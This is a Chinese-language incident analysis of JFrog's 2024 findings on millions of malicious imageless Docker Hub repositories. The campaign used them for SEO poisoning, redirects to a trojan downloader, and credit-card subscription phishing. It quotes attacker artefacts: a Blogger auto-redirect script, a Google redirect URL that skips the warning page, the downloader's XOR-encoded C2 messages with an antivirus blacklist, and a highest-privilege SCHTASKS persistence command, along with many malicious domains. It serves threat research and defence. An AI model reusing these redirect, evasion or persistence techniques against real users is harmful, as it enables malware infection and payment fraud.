# [事件] Docker Hub 281万恶意无镜像仓库SEO投毒与钓鱼跳转案（JFrog 2024）

* **攻击类型**：高危权限诱导 / 软件供应链与开发者平台 SEO 投毒（无镜像空壳仓库诱导下载木马与钓鱼欺诈）
* **活跃时间与地区**：2021 年上半年至 2023 年 8 月（持续运作逾 3 年，JFrog 于 2024 年 4 月公开披露） · 波及全球 Docker Hub 访客及通过搜索引擎检索盗版软件、游戏外挂与免费电子书的用户（Downloader 载荷通过 `excludeGeoTargeting` 排除了 `RU`、`AZ`、`AM`、`BY` 四个国家/地区） · 全站约 1,500 万个公开仓库中，约 460 万个（30%）为无镜像（imageless）仓库；JFrog 归因查明其中 **281 万个（占全站 18.7%）** 属大规模恶意活动（连同额外疑似垃圾/不当仓库共向 Docker 安全团队披露下架 **320 万个**），涉及 **208,739 个**自动化注册账号，按活动分类为：
  * **Downloader（恶意下载器）**：**1,453,228** 个仓库（占全站 9.7%），**9,309** 个账号；
  * **eBook Phishing（电子书钓鱼）**：**1,069,160** 个仓库（占全站 7.1%），**1,042** 个账号；
  * **Website SEO（长期占位/疑似压测）**：**215,451** 个仓库（占全站 1.4%），**194,699** 个账号（单账号仅发布 1 个名为 `website` 的仓库，用户名呈 `axaaaaaxxx` 规律）；
  * **Other suspicious imageless（其他可疑无镜像仓库，每组不足 1,000 个）**：**76,025** 个仓库（占全站 0.5%），**3,689** 个账号。
* **涉事软件与样本**：
  * **被滥用平台与合法跳板**：Docker Hub（`hub.docker.com`）、其他审核宽松的开放贡献平台（`Website SEO` 复用用户名跨平台投毒）、`blogger.com`（JS 定时跳转跳板）、Google 开放重定向（`www.google.com/url` 配合未公开 `usg` 签名参数绕过安全提示）。
  * **伪装软件与钓鱼诱饵**：盗版/破解软件（如 `CRACK-IDA-Pro-V6-8-150423-And-HEX-Rays-Decompiler-ARM-X86-X64-iDAPROl.zip`）、游戏外挂/修改包（如 `Truck Simulator APK Para`）、免费电子书完整版下载、处方药售卖钓鱼站（`https[://]www[.******medz*****.]com`）。
  * **恶意载荷与持久化**：Delphi 编写的通用木马下载器 `freehtmlvalidator.exe`（落地路径 `%LOCALAPPDATA%\HTML Free Validator`），通过 `SCHTASKS.exe /Create /TN <random_name> /RL HIGHEST /SC DAILY` 创建最高权限每日计划任务并按商业推广列表（`offers`）捆绑投放多款第三方可执行木马。
  * **C2 与分发/钓鱼域名**：`http://soneservice[.]shop/new/net_api`（C2）、`failhostingpolp[.]ru`、`gts794[.]com`、`totrakto[.]com`、`rd[.]lesac[.]ru`、`urlin[.]us`。
  * **仿冒短链代理域名（29 个）**：`blltly[.]com`、`ltlly[.]com`（文中亦作 `bltlly[.]com`）、`byltly[.]com`、`bytlly[.]com`、`cinurl[.]com`、`fancli[.]com`、`geags[.]com`、`gohhs[.]com`、`imgfil[.]com`、`jinyurl[.]com`、`miimms[.]com`、`picfs[.]com`、`shoxet[.]com`、`shurll[.]com`、`ssurll[.]com`、`tinourl[.]com`、`tinurli[.]com`、`tinurll[.]com`、`tiurll[.]com`、`tlniurl[.]com`、`tweeat[.]com`、`urlca[.]com`、`urlcod[.]com`、`urlgoal[.]com`、`urllie[.]com`、`urllio[.]com`、`urloso[.]com`、`urluso[.]com`、`urluss[.]com`、`vittuv[.]com`（分别仿冒 `bitly.com`、`tinyurl.com`、`urlgo.in`、`imgflip.com` 等）。
  * **端侧高危操作**：Windows 端执行未签名 EXE 下载器、静默创建 `/RL HIGHEST` 最高权限计划任务持久化、捆绑安装恶意广告/第三方可执行程序；Web 端诱骗输入信用卡信息并暗绑每月 40–60 欧元订阅扣费。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：自动化批量建仓与平台 SEO 占坑（接触与引流）

* **行为序列与强迫交互**：
  1. 攻击者利用自动化脚本批量注册 **208,739 个** Docker Hub 账号，在 2021 年上半年（Downloader 与 eBook Phishing 集中爆发）、2023 年 8 月（Downloader 二次活跃）以及跨度三年的日常投放中，累计创建 **281 万个**无任何容器镜像（imageless）的空壳仓库——高峰期使全站单日新建仓库数量暴增至正常水平（工作日高、周末低）的 **10 倍**。
  2. 这些仓库无法被 Docker Engine 或 Kubernetes 拉取运行，但攻击者利用 Docker Hub 允许维护者使用 HTML 格式编写仓库描述与文档（Overview/Documentation）的社区功能，批量填入盗版软件下载、游戏外挂（如 `Truck Simulator APK Para`）、免费电子书或在线处方药等自动生成的 SEO 文本及跳转链接，借 Docker Hub 高权重域名在搜索引擎中排至前列截流访客（上述恶意仓库均无 `Docker Official Image`、`Verified Publisher` 或 `Sponsored OSS` 官方可信标识）。
  3. 其中另有一支持续三年的 `Website SEO` 活动（215,451 个仓库，平均一账号建一个名为 `website` 的仓库，用户名呈 `axaaaaaxxx` 格式）在描述中填入无意义短语或社交网站垃圾外链，并在其他内容审核宽松的开放平台同步注册，疑似作为正式恶意投放前的压力测试。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（恶意仓库文档页诱导文案）】**
> * 恶意空壳仓库在 Docker Hub 描述页（Overview）以 HTML 文本宣称提供盗版商业软件、游戏修改版/外挂（如 `Truck Simulator APK Para`）、免费完整版电子书（free full version of the eBook）或在线购买处方药渠道，并在正文嵌入看似常规短链的下载或跳转入口，诱使搜索进入的访客点击外跳。

![阶段 1 实景（报告原图）：Docker Hub 公开仓库列表与官方可信内容（Trusted Content）筛选界面示例](../../assets/report_screenshots/p1_perm/jfrog-com-1fc029bdaa_6ade4ec3.png)

#### 阶段 2：仿冒短链动态代理与合法平台跳板重定向（诱导跳转）

* **行为序列与强迫交互**：
  1. **2021 年第一轮（仿冒短链代理模式）**：Downloader 仓库内嵌入仿冒 `bitly.com`、`tinyurl.com`、`urlgo.in`、`imgflip.com` 的欺诈性短链（如 `blltly[.]com/1w1w1`）。此类短链并不真正压缩原始 URL，而是编码目标文件名并充当恶意 CDN 代理——每次访问都会动态生成新的落盘路径（例如跳往 `https[://]failhostingpolp[.]ru/9ebeb1ba574fb8e786200c62159e77d15UtXt7/x60VKb8hl1YelOv1c5X1c0BuVzmFZ8-teb-LRH8w`），且当上游服务器被关停时自动切换至新存活节点，直至安全厂商将这批域名大面积拉黑。
  2. **2023 年 8 月第二轮（合法平台免警告重定向绕过）**：为规避浏览器与安全厂商拦截，攻击者不再在仓库内直接放恶意域名，而是改用两种合法资源作跳板：
     * **Blogger 定时跳转页**：将访客导流至托管在 `blogger.com` 的页面，由内嵌 JavaScript 从 URL 参数 `el` 取值，在 **500 毫秒**后自动将 `window.location` 重定向至 `https://gohhs.com/<参数>`；
     * **Google 开放重定向静默绕过**：构造 `https://www.google.com/url?q=https://urlin.us/2vwNSW&sa=D&sntz=1&usg=AOvVaw1A6cBKittNvLawLc7IB9M0`，利用未公开的签名参数 `usg` 禁用 Google 默认的“Redirect Notice（重定向安全提示）”警告页面，使访客被无感知自动转发至恶意着陆站 `gts794[.]com` 或 `failhostingpolp[.]ru`。
  3. **eBook Phishing 活动跳转**：近百万个盗版电子书仓库中的链接统一先跳转至中转页面 `http://rd[.]lesac[.]ru/`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（此阶段通过 500 毫秒定时 JS 跳转及带 `usg` 签名参数的 Google 无警告重定向刻意消除界面提示）。

#### 阶段 3：虚假下载向导与信用卡订阅钓鱼表单（诱导执行与输入）

* **行为序列与强迫交互**：
  1. **分支 A（Downloader 恶意下载向导）**：无论访客在着陆页点击下载何种名字的软件，最终落地的始终是同一个带有 EXE 安装程序的压缩包。用户解压运行后，木马首先将主程序 `freehtmlvalidator.exe` 安装至 `%LOCALAPPDATA%\HTML Free Validator`，并向 C2 `http://soneservice[.]shop/new/net_api` 回传系统区域设置（`locale`）与本机指纹，获取经过本地化适配的界面布局与“承诺软件”链接，随即在桌面弹出伪装为 **“Download Assistant”** 的安装对话框，诱导用户点击确认安装其所宣称的目标软件。
  2. **分支 B（eBook Phishing 信用卡钓鱼）**：访客进入 `http://rd[.]lesac[.]ru/` 后，页面承诺提供免费完整版电子书，随即依据访客 IP 所属国家随机分发对应地区的钓鱼表单页，诱导受害者填写信用卡明细以解锁下载，同时在页面底部用几乎无法阅读的微小字体暗藏每月 40–60 欧元的连续订阅扣费条款。
  3. **分支 C（处方药钓鱼）**：部分恶意仓库直接将访客引导至 `https[://]www[.******medz*****.]com`，以低价/免繁琐流程购买处方药为由，诱导输入信用卡支付信息。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Downloader 安装向导与钓鱼着陆页文案）】**
> * 下载器向导界面（Download Assistant）向受害者提议下载并安装其在 Docker Hub 恶意仓库中所宣称的目标软件（例如承诺提供 `CRACK-IDA-Pro-V6-8-150423-And-HEX-Rays-Decompiler-ARM-X86-X64-iDAPROl.zip`）。
> * 电子书钓鱼页（`http://rd[.]lesac[.]ru/`）承诺提供电子书“免费完整版（free full version of the eBook）”，随后要求输入信用卡信息，并在页脚使用极难辨认的微小字体标注订阅每月收取 40–60 欧元（40-60€ per month）。
> * 处方药钓鱼网站（`www[.******medz*****.]com`）承诺可购得仅凭处方销售的药品，诱导访客提交信用卡资料。

#### 阶段 4：静默捆绑投放商业木马与最高权限计划任务持久化（收割与驻留）

* **行为序列与强迫交互**：
  1. 在 Downloader 场景中，一旦用户在“Download Assistant”弹窗点击接受，程序除了从 `file.download_url` 拉取并安装所承诺的软件外，还会解析 C2 返回的 `offers` 列表，在校验当前终端不在排除国家（`RU`、`AZ`、`AM`、`BY`）且未命中杀软黑名单（`avast`、`avg`、`avira`、`nod32`、`mcafeeep`、`windef`）后，静默下载列表中全部第三方恶意可执行文件（含广告推广计费参数 `advertiser_id`、`groupOffer_id`、`price`、`tarif`）。
  2. 随后执行系统命令 `SCHTASKS.exe /Create /TN <random_name> /RL HIGHEST /SC DAILY`，以最高运行权限创建每日自启动计划任务，实现持久驻留与按安装量变现。
  3. 在 eBook 与处方药钓鱼场景中，攻击者完成受害者信用卡信息窃取，并将未察觉页脚小字条款的访客隐蔽注册为每月 40–60 欧元的循环扣费订阅户。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

1. **Blogger 合法平台定时跳转脚本（2023 年第二轮规避检测手法）**：
```html
<script type='text/javascript'>
  var c = new URL(window.location).searchParams.get('el');
  if(c!=null){
    setTimeout('write()', 500);
    setTimeout('Redirect()', 0);
  }else{
  	window.setTimeout(function(){
     document.getElementById('redir').href='https://gohhs.com/';
   }, 500);
  }
  function write()
  {
   document.getElementById('redir').href='https://gohhs.com/'+c;
 }
 function Redirect()
 {
   window.location.replace('https://gohhs.com/'+c);
 }
</script>
```

2. **Google 开放重定向绕过警告页构造**：
   * 常规 `https://www[.]google[.]com/url?q=https%3A%2F%2Fexample.us%2F` 会展示外跳安全提示页；攻击者附加 `sa=D&sntz=1&usg=AOvVaw1A6cBKittNvLawLc7IB9M0` 签名参数后即可直接无提示重定向至 `https://urlin.us/2vwNSW`。

3. **Downloader 主载荷逆向与 C2 通信协议**：
   * **编译环境与落盘路径**：使用 **Embarcadero RAD Studio 27.0**（Delphi 现代继任环境）编写；主程序 `freehtmlvalidator.exe` 释放于 `%LOCALAPPDATA%\HTML Free Validator`。
   * **HTTP POST 加密 JSON 协议**：向 `http://soneservice[.]shop/new/net_api` 发送 POST 请求。JSON 字段名使用三字节密钥 **`"*2k"`** 异或并转 Hex，字段值使用 **`"787"`** 异或并转 Hex：
     ```json
     // 原始发送报文（Hex-XOR 编码）
     {
         "5E4B1B4F": "4D571F435C025E5B0A465B114B4602455C0F4B460A",
         "465B0F": "664eed76ed570dbb4cba2bdcb3479b5f",
         "4E531F4B": "en"
     }
     // 解码后明文：获取基于本地语言环境的 Delphi 界面布局
     {
         "type": "getinitializationdata",
         "lid": "664eed76ed570dbb4cba2bdcb3479b5f",
         "data": "en"
     }
     ```
   * **系统画像上报与下发控制字段**：随后发送 `initialization` 请求，收集操作系统信息、硬件、已安装浏览器、.NET Framework 版本、运行进程及网卡适配器信息。服务端返回 `file` 对象（承诺软件下载地址）及按次计费的 `offers` 列表，包含地理排除、杀软黑名单及疑似广告网络计费字段：
     ```json
     "file": {
         "download_url": "http:\/\/totrakto.com\/CRACK-IDA-Pro-V6-8-150423-And-HEX-Rays-Decompiler-ARM-X86-X64-iDAPROl.zip",
         "name": "CRACK-IDA-Pro-V6-8-150423-And-HEX-Rays-Decompiler-ARM-X86-X64-iDAPROl.zip",
         "size": 64918480
     }
     ```
     ```json
     "excludeGeoTargeting": ["RU", "AZ", "AM", "BY"],
     "blackAvList": ["avast", "avg", "avira", "nod32", "mcafeeep", "windef"],
     "advertiser_id": 7,
     "groupOffer_id": 43,
     "price": 0.064,
     "price_usd": 0.064,
     "tarif": 0.08,
     "use_balance": "0"
     ```
   * **持久化命令**：`SCHTASKS.exe /Create /TN <random_name> /RL HIGHEST /SC DAILY`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [JFrog Security discovers coordinated attacks on Docker Hub planting millions of malicious repositories](https://jfrog.com/blog/attacks-on-docker-with-millions-of-malicious-repositories-spread-malware-and-phishing-scams)
